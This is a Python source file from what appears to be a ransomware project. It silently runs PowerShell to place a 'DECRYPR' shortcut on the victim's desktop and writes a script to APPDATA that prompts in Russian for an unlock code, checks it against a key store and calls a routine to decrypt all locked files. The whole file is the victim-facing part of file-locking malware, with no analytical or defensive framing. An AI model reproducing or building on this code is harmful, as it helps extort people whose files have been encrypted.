# decrypt_icon.py
import os
import sys
import subprocess
from config import APPDATA

ICON_PATH = os.path.join(os.path.expanduser("~"), "Desktop", "DECRYPR.lnk")
SCRIPT_PATH = os.path.join(APPDATA, "decrypt.py")


def _create_shortcut():
    try:
        desktop = os.path.join(os.path.expanduser("~"), "Desktop")
        os.makedirs(desktop, exist_ok=True)
        target = sys.executable
        ps = (
            f'$s=(New-Object -ComObject WScript.Shell).CreateShortcut("{ICON_PATH}");'
            f'$s.TargetPath="{target}";'
            f'$s.Arguments="--decrypt";'
            f'$s.IconLocation="{target},0";'
            f'$s.Save()'
        )
        subprocess.run(["powershell", "-NoProfile", "-Command", ps],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass


def _write_script():
    code = '''import os, sys, tkinter as tk
from tkinter import simpledialog, messagebox
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import key_store, file_locker

def main():
    root = tk.Tk()
    root.withdraw()
    code = simpledialog.askstring("DECRYPR", "Введите код:")
    if not code:
        root.destroy()
        return
    if code.strip() == key_store.get_code():
        n = file_locker.decrypt_all()
        messagebox.showinfo("DECRYPR", f"Расшифровано: {n}")
    else:
        messagebox.showerror("DECRYPR", "Неверный код")
    root.destroy()

if __name__ == "__main__":
    main()
'''
    with open(SCRIPT_PATH, "w", encoding="utf-8") as f:
        f.write(code)


def install_icon():
    _write_script()
    _create_shortcut()
